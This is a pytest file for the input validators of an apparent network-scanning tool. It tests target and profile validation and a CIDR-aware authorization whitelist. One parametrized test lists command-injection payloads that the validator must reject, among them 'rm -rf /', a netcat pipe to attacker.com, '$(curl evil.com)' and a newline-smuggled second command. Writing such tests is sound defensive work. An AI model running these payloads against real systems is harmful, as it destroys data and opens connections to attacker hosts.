"""
Tests for input validation — the primary defense against command injection
and unauthorized scanning.
"""

import os
import tempfile
import pytest

from backend.validators import (
    validate_target, validate_profile, is_authorized_target,
    ValidationError, is_valid_ip, is_valid_hostname
)


def test_valid_ip_accepted():
    assert validate_target("192.168.1.10") == "192.168.1.10"


def test_valid_hostname_accepted():
    assert validate_target("scanme.nmap.org") == "scanme.nmap.org"


@pytest.mark.parametrize("payload", [
    "10.0.0.1; rm -rf /",
    "10.0.0.1 && whoami",
    "10.0.0.1 | nc attacker.com 4444",
    "$(curl evil.com)",
    "`whoami`",
    "10.0.0.1\nnmap -sV target2",
    "target' OR '1'='1",
])
def test_command_injection_attempts_rejected(payload):
    with pytest.raises(ValidationError):
        validate_target(payload)


def test_empty_target_rejected():
    with pytest.raises(ValidationError):
        validate_target("")


def test_invalid_profile_rejected():
    with pytest.raises(ValidationError):
        validate_profile("nonexistent_profile")


def test_valid_profile_accepted():
    assert validate_profile("basic") == "basic"


def test_authorized_target_exact_match():
    with tempfile.NamedTemporaryFile(mode="w", delete=False, suffix=".txt") as f:
        f.write("10.0.1.25\nscanme.nmap.org\n")
        path = f.name

    try:
        assert is_authorized_target("10.0.1.25", path) is True
        assert is_authorized_target("10.0.1.26", path) is False
    finally:
        os.unlink(path)


def test_authorized_target_cidr_match():
    with tempfile.NamedTemporaryFile(mode="w", delete=False, suffix=".txt") as f:
        f.write("10.0.1.0/24\n")
        path = f.name

    try:
        assert is_authorized_target("10.0.1.50", path) is True
        assert is_authorized_target("10.0.2.50", path) is False
    finally:
        os.unlink(path)


def test_unauthorized_target_rejected_with_empty_whitelist():
    with tempfile.NamedTemporaryFile(mode="w", delete=False, suffix=".txt") as f:
        path = f.name  # empty file

    try:
        assert is_authorized_target("8.8.8.8", path) is False
    finally:
        os.unlink(path)
